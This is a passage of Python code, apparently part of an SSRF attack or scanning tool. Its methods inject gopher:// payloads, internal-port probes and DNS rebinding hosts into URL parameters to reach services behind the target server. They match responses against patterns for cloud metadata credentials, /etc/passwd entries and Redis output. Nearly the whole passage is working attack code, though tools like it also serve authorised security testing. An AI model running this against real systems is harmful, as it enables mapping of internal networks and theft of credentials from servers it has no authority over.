    async def _test_gopher_chain(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Test gopher:// protocol for internal service exploitation."""
        results = []
        for payload, gopher_type, indicators in self._GOPHER_PAYLOADS:
            try:
                test_url = self._inject_param(url, param, params, payload)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=8),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')

                for ind in indicators:
                    if ind.search(body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type=gopher_type,
                            payload_used=payload[:100],
                            evidence=body[:300],
                            target_reached=gopher_type.replace("gopher_", ""),
                            confidence=0.90,
                            severity="critical",
                        ))
                        return results  # One hit is enough
            except Exception:
                continue
        return results

    async def _ssrf_port_scan(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Quick internal port scan via SSRF — top 10 most valuable ports."""
        results = []
        top_ports = [80, 443, 3306, 5432, 6379, 9200, 8080, 27017, 11211, 2379]
        open_ports = []

        for port in top_ports:
            payload = f"http://127.0.0.1:{port}/"
            try:
                test_url = self._inject_param(url, param, params, payload)
                start = time.monotonic()
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=5),
                                      allow_redirects=False) as resp:
                    body = await resp.text(errors='replace')
                    elapsed = time.monotonic() - start

                # Open port: response differs from typical "connection refused"
                if resp.status < 500 and len(body) > 10:
                    open_ports.append(port)
            except Exception:
                continue

        if open_ports:
            results.append(SSRFResult(
                url=url,
                parameter=param,
                vulnerable=True,
                ssrf_type="internal_portscan",
                payload_used="http://127.0.0.1:<port>/",
                evidence=f"Open internal ports: {open_ports}",
                target_reached=f"{len(open_ports)} internal ports open",
                confidence=0.75,
                severity="high",
            ))

        return results

    async def _test_dns_rebinding(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession,
    ) -> List[SSRFResult]:
        """Test DNS rebinding to bypass SSRF filters."""
        results = []
        for rebind_url in self._DNS_REBINDING_HOSTS[:2]:
            try:
                test_url = self._inject_param(url, param, params, rebind_url)
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=8),
                                      allow_redirects=True) as resp:
                    body = await resp.text(errors='replace')

                # Check if internal content was returned
                internal_indicators = [
                    re.compile(r'ami-id|instance-id|hostname|security-credentials', re.I),
                    re.compile(r'root:.*:0:0:', re.I),
                    re.compile(r'redis_version|cluster_name', re.I),
                ]
                for ind in internal_indicators:
                    if ind.search(body):
                        results.append(SSRFResult(
                            url=url,
                            parameter=param,
                            vulnerable=True,
                            ssrf_type="dns_rebinding",
                            payload_used=rebind_url,
                            evidence=body[:300],
                            target_reached="Internal service via DNS rebinding",
                            confidence=0.85,
                            severity="critical",
                        ))
                        return results
            except Exception:
                continue
        return results

    # ──────────────────────────────────────────────────────────
    # Port scanning via SSRF
    # ──────────────────────────────────────────────────────────

    async def scan_ports(
        self, url: str, param: str, session: aiohttp.ClientSession,
        target_ip: str = "127.0.0.1",
        ports: List[int] = None,
    ) -> Dict[int, str]:
        """Use SSRF to port scan internal hosts."""
        if ports is None:
            ports = [21, 22, 23, 25, 80, 443, 3306, 5432, 6379, 8080, 8443, 9200, 11211, 27017]

        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        open_ports = {}

        for port in ports:
            payload = f"http://{target_ip}:{port}/"
            try:
                test_url = self._inject_param(url, param, params, payload)
                start = time.monotonic()
                async with session.get(test_url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=5)) as resp:
                    body = await resp.text(errors='replace')
                    elapsed = time.monotonic() - start

                # Port open indicators: different response than closed ports
                if resp.status < 500 and len(body) > 10:
                    open_ports[port] = body[:50]
                    logger.info(f"[SSRF] Open port {port} on {target_ip}")

            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

            await asyncio.sleep(0.05)

        return open_ports

    # ──────────────────────────────────────────────────────────
    # Utility
    # ──────────────────────────────────────────────────────────

    def _inject_param(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with modified parameter value."""
        parsed = urlparse(url)
        new_params = {}
        for k, v in params.items():
            if k == param:
                new_params[k] = value
            else:
                new_params[k] = v[0] if isinstance(v, list) else v
        new_query = urlencode(new_params, doseq=False)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                          parsed.params, new_query, parsed.fragment))
